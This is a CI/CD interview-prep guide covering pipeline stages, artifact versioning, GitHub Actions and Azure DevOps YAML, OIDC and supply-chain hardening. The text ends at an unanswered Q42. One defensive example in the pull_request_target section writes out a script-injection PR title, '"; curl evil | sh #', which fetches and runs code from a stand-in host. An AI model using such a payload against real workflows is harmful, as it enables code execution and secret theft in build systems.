# CI/CD — Interview Concepts

**How to use:** Open each answer with the bold one-liner. Then use the explanation and the YAML to show you've built real pipelines. Learn the **Follow-up trap** for each question — that is where interviews are usually decided. Covers GitHub Actions, Azure DevOps, Jenkins, DevSecOps and supply-chain security as of late 2026. The final question is a full end-to-end design answer you can adapt.

## Table of Contents

1. [CI/CD Fundamentals](#1-cicd-fundamentals) (Q1–Q10)
2. [GitHub Actions](#2-github-actions) (Q11–Q30)
3. [Azure DevOps Pipelines](#3-azure-devops-pipelines) (Q31–Q44)
4. [Jenkins](#4-jenkins) (Q45–Q56)
5. [DevSecOps & Software Supply Chain](#5-devsecops--software-supply-chain) (Q57–Q67)
6. [Deployment, Release & Rollback](#6-deployment-release--rollback) (Q68–Q75)
7. [Pipeline Optimisation, Monorepos & Scenarios](#7-pipeline-optimisation-monorepos--scenarios) (Q76–Q85)

---

## 1. CI/CD Fundamentals

### Q1. CI vs Continuous Delivery vs Continuous Deployment?
**Level:** Basic

**Continuous Integration: every change is merged often and automatically built and tested. Continuous Delivery: every change that passes is *releasable* and deployed to production with a manual approval. Continuous Deployment: every change that passes goes to production automatically, with no human gate.**

| | CI | Continuous Delivery | Continuous Deployment |
|---|---|---|---|
| Trigger | Every push/PR | Every merge to main | Every merge to main |
| Output | Tested build + artifact | Artifact deployed to staging, prod-ready | Artifact in production |
| Prod release | — | Manual approval (button) | Automatic |
| Requires | Fast tests | + automated deployment, env parity | + strong tests, monitoring, auto rollback, feature flags |

> **Follow-up trap:** "Is merging to main once a week with a build server 'CI'?" No. CI is a practice: integrating small changes at least daily. A build server alone with long-lived branches is just automated builds.

### Q2. What stages does a well-designed pipeline have?
**Level:** Basic

**Fast feedback first, expensive checks later: checkout → lint/format → unit tests + SAST + secret scan → build artifact/image → SCA + image scan + SBOM + sign → push to registry → deploy to dev/test → integration/contract/E2E tests + DAST → promote to staging → approval → production (progressive) → post-deploy verification.**

Design principles:
- **Fail fast:** cheapest and fastest checks first, run in parallel.
- **Build once, deploy many:** the same artifact goes through every environment.
- **Everything as code:** pipeline YAML in the repo, reviewed like code.
- **Idempotent, repeatable deployments.**
- **Security gates as policy, not a manual review.**

> **Follow-up trap:** "Where do you put E2E tests that take 40 minutes?" Not on every PR. Run a smoke subset on PRs, the full suite post-merge or nightly in parallel shards, and never block developer feedback on them.

### Q3. What does "build once, deploy many" mean and why?
**Level:** Intermediate

**Build the artifact (container image, JAR, zip) exactly once, give it an immutable version, and promote that same artifact through dev → staging → prod, injecting only configuration per environment. Rebuilding per environment means prod runs something that was never tested.**

```
commit abc123 → build → registry/app@sha256:9f1e… (tag 1.8.0, sha-abc123)
                         ├─ deploy dev      (config: dev)
                         ├─ deploy staging  (config: staging)
                         └─ deploy prod     (config: prod)   same digest
```

> **Follow-up trap:** "So how does the image know it's prod?" Config is external: environment variables, ConfigMaps, secrets from a vault, or Helm values per env. Never bake environment config or secrets into the image.

### Q4. What is an immutable artifact and how do you version it?
**Level:** Intermediate

**An immutable artifact never changes once published: the same version always means the same bytes. Version with semver for releases plus the Git SHA for traceability, enable tag immutability in the registry, and deploy by digest.**

```bash
docker build -t $REG/orders:1.8.0 -t $REG/orders:sha-${GITHUB_SHA::7} .
docker push --all-tags $REG/orders
# deploy by digest
image: $REG/orders@sha256:9f1e...
```
ECR: `imageTagMutability = IMMUTABLE`. ACR: lock tags with `az acr repository update --write-enabled false`.

> **Follow-up trap:** "Why not deploy `:latest`?" You can't tell what's running, rollback is impossible (latest moved), and nodes may cache different images under the same tag. Even a fixed tag can be overwritten unless the registry is immutable — a digest cannot.

### Q5. Explain semantic versioning and how pipelines automate it.
**Level:** Basic

**SemVer is MAJOR.MINOR.PATCH: major = breaking change, minor = backward-compatible feature, patch = bug fix. Pipelines derive it from Conventional Commits (`feat:`, `fix:`, `feat!:`) with tools like semantic-release or release-please, or from Git tags (GitVersion).**

```
fix: handle null customer id        -> 1.8.0 -> 1.8.1
feat: add refund endpoint           -> 1.8.1 -> 1.9.0
feat!: drop v1 API                  -> 1.9.0 -> 2.0.0
```
Pre-releases: `2.0.0-rc.1`. Build metadata: `1.9.0+sha.abc123`.

> **Follow-up trap:** "Do microservices need semver?" For internal services deployed continuously, Git SHA or build numbers are often enough. Semver matters for libraries, APIs with external consumers, Helm charts and anything others depend on.

### Q6. What branching strategy works best for CI?
**Level:** Intermediate

**Trunk-based development: short-lived feature branches (hours to a couple of days) merged to main behind PR checks, with feature flags for unfinished work. GitFlow's long-lived develop/release branches conflict with continuous integration and cause merge pain.**

| | Trunk-based | GitHub Flow | GitFlow |
|---|---|---|---|
| Long-lived branches | main only | main only | main, develop, release/*, hotfix/* |
| Release from | main (tags) | main | release branches |
| Fits | CD, microservices | Web apps, SaaS | Versioned/shipped software, multiple supported versions |

> **Follow-up trap:** "How do you release a half-finished feature with trunk-based?" You don't release it — you *deploy* it dark behind a feature flag. Deploy ≠ release.

### Q7. Explain the testing pyramid.
**Level:** Basic

**Many fast, cheap unit tests at the bottom; fewer integration/contract tests in the middle; a small number of slow E2E/UI tests at the top. The higher you go, the slower, more brittle and expensive the tests are.**

```
        /  E2E  \        few, slow, flaky-prone   (Playwright, Cypress)
       /----------\
      / Integration \    API, DB, contract tests  (Testcontainers, Pact)
     /----------------\
    /    Unit tests    \ many, ms each            (JUnit, pytest, Jest)
```
Plus non-functional: performance (k6, JMeter), security (SAST/DAST), chaos.

> **Follow-up trap:** "What's the 'ice cream cone' anti-pattern?" Mostly manual and E2E tests with few unit tests: slow pipelines, flaky results, late bug discovery. For microservices, **contract tests** (Pact) replace much of the E2E layer.

### Q8. What is "shift left"?
**Level:** Basic

**Move quality and security checks earlier in the lifecycle (IDE, pre-commit, PR) where problems are cheaper to fix, instead of finding them in staging or production.**

Examples: pre-commit hooks for secrets, SAST in the PR, IaC scanning on the plan, dependency scanning on every build.

> **Follow-up trap:** "Does shift left mean removing later checks?" No. You still run DAST against running apps and runtime security in prod ("shift right"). Shift left adds earlier feedback.

### Q9. What are quality gates?
**Level:** Intermediate

**Automated pass/fail criteria a change must meet to move forward: tests pass, coverage threshold on new code, no critical vulnerabilities, no high-severity SAST findings, policy checks pass, plan has no destroys in prod.**

Enforced through required status checks on protected branches (GitHub branch rulesets, Azure Repos branch policies) or environment checks before deploy.

> **Follow-up trap:** "Coverage gate at 80% on the whole codebase — good idea?" It blocks teams on legacy code and encourages useless tests. Gate on *new code* coverage instead (e.g. SonarQube "Clean as You Code").

### Q10. Pipeline as code — why?
**Level:** Basic

**Pipeline definitions live as YAML/Groovy in the repo, versioned with the app, reviewed in PRs, reproducible, and branch-specific. Click-configured jobs (Jenkins freestyle, Azure DevOps classic) drift, aren't reviewed and can't be restored easily.**

> **Follow-up trap:** "If pipelines are in the repo, can a developer weaken security checks in their PR?" Yes, unless you enforce it: required reusable workflows/templates (GitHub rulesets with required workflows, Azure DevOps `extends` templates with "required template" checks), CODEOWNERS on pipeline files, and environment protections that the PR can't change.

---

## 2. GitHub Actions

### Q11. Explain the anatomy of a GitHub Actions workflow.
**Level:** Basic

**A workflow (`.github/workflows/*.yml`) is triggered by events (`on:`). It contains jobs, which run on runners in parallel by default (ordered with `needs`). Each job has steps that either `run` shell commands or `uses` an action.**

```yaml
name: ci
on:
  pull_request:
    branches: [main]
  push:
    branches: [main]
permissions:
  contents: read
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - uses: actions/setup-node@v4
        with:
          node-version: 22
          cache: npm
      - run: npm ci
      - run: npm test
  build:
    needs: test
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - run: docker build -t app:${{ github.sha }} .
```

> **Follow-up trap:** "Do jobs share a filesystem?" No. Every job runs on a fresh runner. Pass files with artifacts and values with job `outputs`.

### Q12. What are common workflow triggers?
**Level:** Basic

**`push`, `pull_request`, `pull_request_target`, `workflow_dispatch` (manual with inputs), `schedule` (cron), `workflow_call` (reusable), `workflow_run` (after another workflow), `release`, `repository_dispatch` (external API), `merge_group` (merge queue).**

```yaml
on:
  push:
    branches: [main]
    paths: ["services/orders/**"]
    tags: ["v*"]
  schedule:
    - cron: "0 3 * * 1-5"     # UTC
  workflow_dispatch:
    inputs:
      environment:
        type: choice
        options: [dev, staging, prod]
```

> **Follow-up trap:** "My scheduled workflow stopped running. Why?" In public repos scheduled workflows are disabled after 60 days of no repository activity. Also, `schedule` only runs on the default branch and can be delayed at busy times.

### Q13. GitHub-hosted vs self-hosted runners vs ARC?
**Level:** Intermediate

**GitHub-hosted runners are fresh, managed VMs per job (zero maintenance, billed per minute, larger sizes and GPU available). Self-hosted runners run on your machines: private network access, custom hardware, cheaper at scale, but you own patching and security. Actions Runner Controller (ARC) autoscales ephemeral self-hosted runners as pods on Kubernetes.**

```yaml
runs-on: ubuntu-latest
runs-on: [self-hosted, linux, x64, prod-vpc]
runs-on: arc-runner-set          # ARC scale set name
```

> **Follow-up trap:** "Why should self-hosted runners never be used with public repos?" Anyone can open a PR that runs code on your runner, inside your network. Even in private repos, use **ephemeral** runners (one job, then destroyed) so a job can't leave malware for the next one.

### Q14. How does a matrix build work?
**Level:** Basic

**`strategy.matrix` expands one job into many parallel jobs, one per combination. `include`/`exclude` adjust combinations, `fail-fast` controls cancelling siblings, and `max-parallel` limits concurrency.**

```yaml
jobs:
  test:
    runs-on: ${{ matrix.os }}
    strategy:
      fail-fast: false
      max-parallel: 4
      matrix:
        os: [ubuntu-latest, windows-latest]
        node: [20, 22]
        include:
          - os: ubuntu-latest
            node: 24
            experimental: true
        exclude:
          - os: windows-latest
            node: 20
    continue-on-error: ${{ matrix.experimental == true }}
    steps:
      - uses: actions/setup-node@v4
        with: { node-version: "${{ matrix.node }}" }
```
A matrix can also be built dynamically from a previous job's JSON output with `fromJSON()` — the standard monorepo pattern.

> **Follow-up trap:** "What's the max number of matrix jobs?" 256 per workflow run. Large dynamic matrices hit it.

### Q15. How do you pass data between steps and jobs?
**Level:** Intermediate

**Between steps: write to `$GITHUB_OUTPUT` (step outputs) or `$GITHUB_ENV`. Between jobs: declare job `outputs` mapped from step outputs and read them through `needs.<job>.outputs`. Files go through artifacts.**

```yaml
jobs:
  version:
    runs-on: ubuntu-latest
    outputs:
      tag: ${{ steps.v.outputs.tag }}
    steps:
      - id: v
        run: echo "tag=1.8.${{ github.run_number }}" >> "$GITHUB_OUTPUT"
  deploy:
    needs: version
    runs-on: ubuntu-latest
    steps:
      - run: echo "Deploying ${{ needs.version.outputs.tag }}"
```

> **Follow-up trap:** "Can a job output contain a secret?" GitHub drops outputs that contain masked secret values. Don't pass secrets between jobs; fetch them in the job that needs them.

### Q16. Reusable workflows vs composite actions?
**Level:** Advanced

**A reusable workflow (`on: workflow_call`) is a whole workflow — multiple jobs, its own runners, environments and secrets — called as a job. A composite action bundles several *steps* into one step that runs inside the caller's job. Use reusable workflows to standardise whole pipelines; composite actions for repeated step sequences.**

```yaml
# .github/workflows/docker-build.yml (reusable)
on:
  workflow_call:
    inputs:
      image: { type: string, required: true }
    secrets:
      registry_password: { required: false }
    outputs:
      digest:
        value: ${{ jobs.build.outputs.digest }}
jobs:
  build:
    runs-on: ubuntu-latest
    outputs:
      digest: ${{ steps.push.outputs.digest }}
    steps:
      - uses: actions/checkout@v4
      - id: push
        uses: docker/build-push-action@v6
        with: { push: true, tags: "${{ inputs.image }}" }
```
```yaml
# caller
jobs:
  build:
    uses: acme/platform-workflows/.github/workflows/docker-build.yml@v3
    with: { image: ghcr.io/acme/orders:${{ github.sha }} }
    secrets: inherit
```
```yaml
# .github/actions/setup-tools/action.yml (composite)
name: setup-tools
runs:
  using: composite
  steps:
    - uses: hashicorp/setup-terraform@v3
    - shell: bash
      run: curl -sSfL https://raw.githubusercontent.com/aquasecurity/trivy/main/contrib/install.sh | sh -s -- -b /usr/local/bin
```

| | Reusable workflow | Composite action |
|---|---|---|
| Called as | A job (`jobs.x.uses`) | A step (`steps[].uses`) |
| Multiple jobs/runners | Yes | No |
| Environments/approvals | Yes | No |
| Secrets | Passed explicitly or `inherit` | Via inputs/env only |
| Logs | Separate job logs | Collapsed into one step |

> **Follow-up trap:** "Can a reusable workflow be nested?" Yes, but nesting depth and total called workflows are limited. And `env` set at the caller's workflow level is *not* passed into the called workflow — use inputs.

### Q17. How do environments, protection rules and approvals work?
**Level:** Intermediate

**An environment (`environment: prod`) is a deployment target with its own secrets/variables and protection rules: required reviewers, wait timer, allowed branches/tags, and custom deployment protection rules (third-party gates). A job referencing it pauses until the rules pass.**

```yaml
jobs:
  deploy-prod:
    runs-on: ubuntu-latest
    environment:
      name: prod
      url: https://shop.example.com
    steps:
      - run: ./deploy.sh
```

> **Follow-up trap:** "Can a developer bypass prod approval by editing the workflow in a branch?" Not if prod's **deployment branch policy** allows only `main` (or protected tags) and the prod OIDC role trusts only `environment:prod`. Approvals alone don't help if a branch can reach prod secrets.

### Q18. Secrets vs variables — what levels exist?
**Level:** Basic

**Secrets are encrypted and masked in logs; variables (`vars.X`) are plain configuration. Both exist at organisation, repository and environment level; environment level wins over repo, which wins over org.**

```yaml
env:
  API_URL: ${{ vars.API_URL }}
  API_KEY: ${{ secrets.API_KEY }}
```

> **Follow-up trap:** "Are secrets available to workflows triggered by PRs from forks?" No (except `GITHUB_TOKEN` with read-only permissions). That's why people reach for `pull_request_target` — which is dangerous (Q24).

### Q19. How does OIDC from GitHub Actions to AWS work?
**Level:** Advanced

**The job requests a short-lived OIDC token from GitHub (needs `permissions: id-token: write`). AWS STS validates it against an IAM OIDC identity provider for `token.actions.githubusercontent.com` and the role's trust policy conditions (`aud`, `sub`), then returns temporary credentials. No static keys are stored anywhere.**

```yaml
permissions:
  id-token: write
  contents: read
jobs:
  deploy:
    runs-on: ubuntu-latest
    environment: prod
    steps:
      - uses: aws-actions/configure-aws-credentials@v4
        with:
          role-to-assume: arn:aws:iam::111111111111:role/gha-deploy-prod
          aws-region: us-east-1
      - run: aws sts get-caller-identity
```
Trust policy condition:
```json
"StringEquals": {
  "token.actions.githubusercontent.com:aud": "sts.amazonaws.com",
  "token.actions.githubusercontent.com:sub": "repo:acme/orders:environment:prod"
}
```
`sub` formats: `repo:ORG/REPO:ref:refs/heads/main`, `repo:ORG/REPO:environment:prod`, `repo:ORG/REPO:pull_request`.

> **Follow-up trap:** "What's wrong with `StringLike sub = repo:acme/*`?" Every repo in the org (and every branch, every PR) can assume the role. Scope to repo + environment or branch. Also, when a job uses `environment:`, the `sub` becomes `...:environment:<name>`, not `...:ref:...` — a frequent cause of "Not authorized to perform sts:AssumeRoleWithWebIdentity".

### Q20. How does OIDC from GitHub Actions to Azure work?
**Level:** Advanced

**Create a federated identity credential on an Entra ID app registration or a user-assigned managed identity, with issuer `https://token.actions.githubusercontent.com`, the exact `subject` (e.g. `repo:acme/orders:environment:prod`) and audience `api://AzureADTokenExchange`. Then `azure/login` exchanges the GitHub token for an Entra token — no client secret.**

```yaml
permissions:
  id-token: write
  contents: read
steps:
  - uses: azure/login@v2
    with:
      client-id: ${{ vars.AZURE_CLIENT_ID }}
      tenant-id: ${{ vars.AZURE_TENANT_ID }}
      subscription-id: ${{ vars.AZURE_SUBSCRIPTION_ID }}
  - run: az aks get-credentials -g rg-prod -n aks-prod
```
```bash
az identity federated-credential create --name gha-prod \
  --identity-name id-gha-deploy --resource-group rg-identity \
  --issuer https://token.actions.githubusercontent.com \
  --subject repo:acme/orders:environment:prod \
  --audiences api://AzureADTokenExchange
```

> **Follow-up trap:** "Azure federated credentials don't support wildcards in subject — so how do you allow many branches?" Create one credential per subject (there's a per-identity limit), use environments as the subject, or use the newer "flexible federated identity credentials" (claims matching expressions) where available.

### Q21. How does caching work in GitHub Actions?
**Level:** Intermediate

**`actions/cache` saves and restores directories keyed by a hash (usually of the lockfile), with `restore-keys` as prefix fallbacks. Setup actions (`setup-node`, `setup-python`, `setup-java`, `setup-go`) have built-in caching. Docker layers can be cached with BuildKit's `type=gha`.**

```yaml
- uses: actions/cache@v4
  with:
    path: ~/.m2/repository
    key: maven-${{ runner.os }}-${{ hashFiles('**/pom.xml') }}
    restore-keys: maven-${{ runner.os }}-
- uses: docker/build-push-action@v6
  with:
    cache-from: type=gha
    cache-to: type=gha,mode=max
```
Caches are scoped by branch: a branch can read caches from itself and the default branch, not from sibling branches.

> **Follow-up trap:** "Cache vs artifact?" Cache = speed-up for dependencies, may be evicted, best effort (10 GB per repo by default, LRU). Artifact = output of a run you need to keep or pass between jobs (build output, reports), retained for a set number of days.

### Q22. How do artifacts work?
**Level:** Basic

**`actions/upload-artifact` stores files from a job; `actions/download-artifact` retrieves them in a later job or run. In v4 artifacts are immutable per name per run and available immediately.**

```yaml
- uses: actions/upload-artifact@v4
  with:
    name: test-report
    path: reports/
    retention-days: 7
- uses: actions/download-artifact@v4
  with:
    name: test-report
```

> **Follow-up trap:** "In a matrix, all jobs upload `name: report` and it fails. Why?" v4 artifact names must be unique within a run. Use `name: report-${{ matrix.os }}` and download with `pattern: report-*` + `merge-multiple: true`.

### Q23. What does `concurrency` do?
**Level:** Intermediate

**`concurrency` makes runs in the same group wait (or cancel). Use it to cancel superseded PR builds and to serialise deployments to the same environment.**

```yaml
concurrency:
  group: ci-${{ github.workflow }}-${{ github.ref }}
  cancel-in-progress: ${{ github.event_name == 'pull_request' }}
jobs:
  deploy:
    concurrency:
      group: deploy-prod
      cancel-in-progress: false      # never kill a running deployment
```

> **Follow-up trap:** "Three deploys queue in the same group — do all three run?" No. A group holds at most one running and one pending run. A newer pending run replaces the older pending one. Good for deploys (latest wins), surprising if you expected a queue.

### Q24. What are the `GITHUB_TOKEN` permissions and the `pull_request_target` risk?
**Level:** Advanced

**`GITHUB_TOKEN` is an automatic, per-job token whose permissions you should set to least privilege (`permissions:` at workflow or job level). `pull_request_target` runs in the context of the *base* repo with secrets and a write token — if it checks out and runs the PR's code, a fork PR can steal secrets ("pwn request").**

```yaml
permissions:
  contents: read       # default everything else to none
  pull-requests: write # only what's needed
```
Rule: with `pull_request_target`, never check out `github.event.pull_request.head.sha` and run build scripts from it. Use `pull_request` for building untrusted code, and a separate `workflow_run` workflow (with no checkout of PR code) for commenting.

> **Follow-up trap:** "What's script injection in Actions?" Using `${{ github.event.pull_request.title }}` directly in `run:` — a title like `"; curl evil | sh #` executes. Pass untrusted values through `env:` and reference them as `"$TITLE"`.

### Q25. Why pin actions to a commit SHA?
**Level:** Intermediate

**Tags like `@v4` are mutable: if the action's repo is compromised, the tag can be moved to malicious code (this happened with `tj-actions/changed-files` in 2025). Pinning to a full commit SHA makes it immutable; Dependabot/Renovate keep the pins updated.**

```yaml
- uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
```
Org-level policy can enforce SHA pinning and an allowlist of actions.

> **Follow-up trap:** "Is pinning enough?" A pinned action can still download unpinned code at runtime (e.g. `curl | sh` of `latest`). Review what third-party actions do, prefer verified creators, and limit `GITHUB_TOKEN` permissions.

### Q26. How do you use expressions, contexts and conditionals?
**Level:** Intermediate

**`${{ }}` evaluates expressions over contexts (`github`, `env`, `vars`, `secrets`, `needs`, `matrix`, `steps`, `runner`, `inputs`). `if:` controls whether a job or step runs, with status functions `success()`, `failure()`, `always()`, `cancelled()`.**

```yaml
- name: Deploy only from main
  if: github.ref == 'refs/heads/main' && github.event_name == 'push'
  run: ./deploy.sh
- name: Notify on failure
  if: failure()
  run: ./notify-slack.sh
- name: Upload logs even if tests failed
  if: ${{ !cancelled() }}
  uses: actions/upload-artifact@v4
  with: { name: logs, path: logs/ }
```

> **Follow-up trap:** "Why does my `if: always()` cleanup step also run when someone cancels?" `always()` includes cancellation. Use `!cancelled()` if you want "success or failure but not cancelled".

### Q27. How do you build only the changed service in a monorepo with Actions?
**Level:** Advanced

**Use `paths` filters for simple cases, or a "detect changes" job that outputs the list of changed services as JSON and drives a dynamic matrix.**

```yaml
jobs:
  changes:
    runs-on: ubuntu-latest
    outputs:
      services: ${{ steps.f.outputs.changes }}
    steps:
      - uses: actions/checkout@v4
      - id: f
        uses: dorny/paths-filter@v3
        with:
          filters: |
            orders:   ['services/orders/**', 'libs/common/**']
            payments: ['services/payments/**', 'libs/common/**']
  build:
    needs: changes
    if: needs.changes.outputs.services != '[]'
    strategy:
      matrix:
        service: ${{ fromJSON(needs.changes.outputs.services) }}
    uses: ./.github/workflows/service-ci.yml
    with: { service: "${{ matrix.service }}" }
```

> **Follow-up trap:** "Required status checks + path filters — what's the problem?" A required check that doesn't run (skipped because of path filter) can leave the PR stuck "waiting". Use a final aggregator job that always runs and is the only required check.

### Q28. How do you trigger deployment manually with inputs?
**Level:** Basic

**`workflow_dispatch` with typed inputs, accessible as `inputs.x`. You can run it from the UI, `gh workflow run`, or the API.**

```bash
gh workflow run deploy.yml -f environment=staging -f version=1.8.0
```

> **Follow-up trap:** "Can anyone with read access run it?" No. It needs write access to the repo. Still protect the target environment with reviewers and branch rules, because anyone with write could pick `prod`.

### Q29. What is a merge queue and why use it?
**Level:** Advanced

**A merge queue tests each PR combined with the PRs ahead of it on the latest main before merging, so main never breaks from two PRs that pass individually but conflict semantically. Workflows must trigger on `merge_group`.**

```yaml
on:
  pull_request:
  merge_group:
```

> **Follow-up trap:** "Isn't 'require branch to be up to date' enough?" It works but forces every PR to rebase and rerun CI after each merge — painful at high PR volume. A merge queue batches and automates that.

### Q30. How do you secure self-hosted runners?
**Level:** Advanced

**Use ephemeral runners (ARC or `--ephemeral`), run them in isolated networks with least-privilege identities, never attach them to public repos, restrict which repos/workflows can use a runner group, don't run as root, and keep images patched.**

> **Follow-up trap:** "A runner has an IAM instance role with admin rights. What's the risk?" Any workflow job on that runner — including a malicious PR in an allowed repo — gets admin in AWS. Give runners no cloud permissions; let each job use OIDC to assume a scoped role.

---

## 3. Azure DevOps Pipelines

### Q31. What is the structure of an Azure DevOps YAML pipeline?
**Level:** Basic

**Pipeline → stages → jobs → steps. Steps are `script`/`bash`/`pwsh` or `task` (prebuilt tasks like `AzureCLI@2`). Jobs run on agents from a pool. Stages run sequentially by default; jobs within a stage run in parallel.**

```yaml
trigger:
  branches: { include: [main] }
  paths: { include: [src/orders/*] }
pr:
  branches: { include: [main] }

pool:
  vmImage: ubuntu-latest

variables:
  - group: orders-common
  - name: imageRepo
    value: orders

stages:
  - stage: Build
    jobs:
      - job: BuildTest
        steps:
          - script: dotnet test
          - task: Docker@2
            inputs:
              containerRegistry: acr-prod-connection
              repository: $(imageRepo)
              command: buildAndPush
              tags: $(Build.BuildId)
  - stage: DeployDev
    dependsOn: Build
    jobs:
      - deployment: Deploy
        environment: orders-dev
        strategy:
          runOnce:
            deploy:
              steps:
                - script: echo deploy
```

> **Follow-up trap:** "`pr:` trigger in YAML doesn't work for my Azure Repos project. Why?" For Azure Repos Git, PR builds are configured through **branch policies** (Build validation), not the `pr:` keyword, which applies to GitHub/Bitbucket repos.

### Q32. Explain template types in Azure Pipelines.
**Level:** Intermediate

**Templates reuse YAML: step, job, stage and variable templates are *included* with `- template:`; `extends` templates wrap the whole pipeline and can enforce structure. Templates take typed `parameters` and can live in a separate repo referenced via `resources.repositories`.**

```yaml
# templates/build-dotnet.yml
parameters:
  - name: project
    type: string
  - name: runTests
    type: boolean
    default: true
steps:
  - script: dotnet build ${{ parameters.project }}
  - ${{ if parameters.runTests }}:
      - script: dotnet test ${{ parameters.project }}
```
```yaml
# azure-pipelines.yml
resources:
  repositories:
    - repository: templates
      type: git
      name: Platform/pipeline-templates
      ref: refs/tags/v2.3.0
extends:
  template: secure-pipeline.yml@templates
  parameters:
    buildSteps:
      - template: build-dotnet.yml@templates
        parameters: { project: src/Orders.csproj }
```

> **Follow-up trap:** "How do you force every pipeline to use your security template?" Add a **"Required template"** check on the protected resource (environment or service connection). Pipelines that don't `extends` the approved template can't use that resource.

### Q33. What are variable groups and how do they link to Key Vault?
**Level:** Intermediate

**A variable group is a shared set of variables in the Library, used by many pipelines. It can be linked to an Azure Key Vault so secrets are fetched at runtime instead of copied into Azure DevOps.**

```yaml
variables:
  - group: orders-prod-kv     # linked to kv-orders-prod
steps:
  - script: ./migrate.sh
    env:
      DB_PASSWORD: $(db-password)   # secrets must be mapped explicitly into env
```
Alternative: the `AzureKeyVault@2` task to fetch secrets in a specific job.

> **Follow-up trap:** "Why is my secret variable empty in the script?" Secret variables are not automatically exposed as environment variables. You must map them with `env:`. That's by design.

### Q34. Compile-time vs runtime expressions?
**Level:** Advanced

**`${{ }}` is evaluated at compile time when the YAML is expanded (template parameters, conditional insertion — can't see runtime outputs). `$[ ]` is evaluated at runtime (variables and conditions using outputs of earlier jobs). `$( )` is macro syntax, replaced just before a task runs.**

```yaml
variables:
  isMain: $[eq(variables['Build.SourceBranch'], 'refs/heads/main')]   # runtime
stages:
  - ${{ if eq(parameters.deployProd, true) }}:                        # compile time
      - stage: Prod
        condition: and(succeeded(), eq(variables.isMain, true))
```

> **Follow-up trap:** "Why can't I use an output variable from a previous stage in `${{ }}`?" It doesn't exist yet at compile time. Use `$[ stageDependencies.Build.BuildJob.outputs['setVer.version'] ]` at runtime.

### Q35. How do you pass output variables between jobs and stages?
**Level:** Advanced

**Set an output with `##vso[task.setvariable variable=x;isOutput=true]` in a named step, then reference it via `dependencies` (same stage) or `stageDependencies` (other stages).**

```yaml
- stage: Build
  jobs:
    - job: Ver
      steps:
        - bash: echo "##vso[task.setvariable variable=tag;isOutput=true]1.8.$(Build.BuildId)"
          name: setVer
- stage: Deploy
  dependsOn: Build
  variables:
    tag: $[ stageDependencies.Build.Ver.outputs['setVer.tag'] ]
  jobs:
    - job: D
      steps:
        - script: echo $(tag)
```

> **Follow-up trap:** "What changes when the producing job is a `deployment` job?" The path includes the strategy hook: `outputs['Deploy_<jobname>.setVer.tag']` style names (e.g. `<job>.<lifecycle-hook>_<job>.<step>.<var>`). Many people get stuck here.

### Q36. What are service connections and what is workload identity federation?
**Level:** Intermediate

**A service connection stores how a pipeline authenticates to an external system (Azure, AWS, Kubernetes, a container registry). For Azure, the recommended type is ARM with workload identity federation: Azure DevOps issues an OIDC token and Entra ID trusts it via a federated credential, so there's no secret to rotate or leak.**

```yaml
- task: AzureCLI@2
  inputs:
    azureSubscription: sc-orders-prod-wif
    scriptType: bash
    scriptLocation: inlineScript
    inlineScript: az aks get-credentials -g rg-prod -n aks-prod
```
Subject format of the federated credential: `sc://<org>/<project>/<service-connection-name>`.

> **Follow-up trap:** "How do you stop any pipeline in the project from using the prod service connection?" Disable "Grant access permission to all pipelines", authorise specific pipelines, and add checks (approvals, branch control = only `refs/heads/main`, required template) on the connection itself.

### Q37. Environments, approvals and checks in Azure DevOps?
**Level:** Intermediate

**An environment is a deployment target with history and resources (Kubernetes namespaces, VMs). Checks on it (and on service connections, agent pools, variable groups, repos) gate any stage that uses it: approvals, branch control, business hours, required template, exclusive lock, invoke Azure Function/REST API, query Azure Monitor alerts.**

> **Follow-up trap:** "Where do approvals live — in YAML?" No. Checks are configured on the *resource* by its owners, not in the pipeline YAML, so a developer can't remove them in a PR. That's the key security difference from putting approvals in code.

### Q38. Explain deployment jobs and their strategies.
**Level:** Advanced

**A `deployment` job targets an environment, records deployment history, and supports `runOnce`, `rolling` (VMs) and `canary` strategies with lifecycle hooks: `preDeploy`, `deploy`, `routeTraffic`, `postRouteTraffic`, `on: failure / success`.**

```yaml
- deployment: DeployOrders
  environment: orders-prod.aks-prod-ns
  strategy:
    canary:
      increments: [10, 50]
      deploy:
        steps:
          - task: KubernetesManifest@1
            inputs:
              action: deploy
              strategy: canary
              percentage: $(strategy.increment)
              manifests: k8s/*.yaml
      postRouteTraffic:
        steps:
          - script: ./smoke-test.sh
      on:
        failure:
          steps:
            - task: KubernetesManifest@1
              inputs: { action: reject, strategy: canary, manifests: k8s/*.yaml }
        success:
          steps:
            - task: KubernetesManifest@1
              inputs: { action: promote, strategy: canary, manifests: k8s/*.yaml }
```

> **Follow-up trap:** "Does a deployment job check out the repo automatically?" No. Deployment jobs download pipeline artifacts but don't run `checkout: self` by default — add it explicitly if you need repo files.

### Q39. What agent pool options exist?
**Level:** Intermediate

**Microsoft-hosted agents (fresh VM per job, no maintenance), self-hosted agents (your VMs/containers, private network access), VM Scale Set agents (autoscaled self-hosted), and Managed DevOps Pools (Microsoft-managed scaling of agents in your own VNet, the newer replacement for VMSS agents).**

> **Follow-up trap:** "Pipeline must deploy to a private AKS cluster. Microsoft-hosted agent can't reach it. Options?" Self-hosted/Managed DevOps Pool agents in a peered VNet, `az aks command invoke`, or switch to GitOps (ArgoCD inside the cluster pulls changes — no inbound access needed).

### Q40. How do conditions and dependsOn work?
**Level:** Intermediate

**`dependsOn` defines stage/job order (empty list = run in parallel). `condition` decides whether it runs; default is `succeeded()`. Combine with variables and branches.**

```yaml
- stage: Prod
  dependsOn: [Staging, SecurityScan]
  condition: and(succeeded(), eq(variables['Build.SourceBranch'], 'refs/heads/main'))
```

> **Follow-up trap:** "I set a custom `condition` and now the stage runs even when the previous stage failed. Why?" A custom condition replaces the default `succeeded()`. Always include `succeeded()` (or `failed()`) explicitly.

### Q41. Pipeline artifacts vs Azure Artifacts?
**Level:** Basic

**Pipeline artifacts are files published by a run and consumed by later stages/pipelines (`publish`/`download`). Azure Artifacts is a package feed (NuGet, npm, Maven, Python, Universal packages) with upstream sources and retention.**

```yaml
- publish: $(Build.ArtifactStagingDirectory)/drop
  artifact: drop
- download: current
  artifact: drop
```

> **Follow-up trap:** "Why use upstream sources in Azure Artifacts?" It proxies and caches npmjs/NuGet.org, so builds keep working when the public registry is down, and you can block or audit packages — a supply-chain control.

### Q42. How do you trigger one pipeline from another?
**Level:** Intermediate

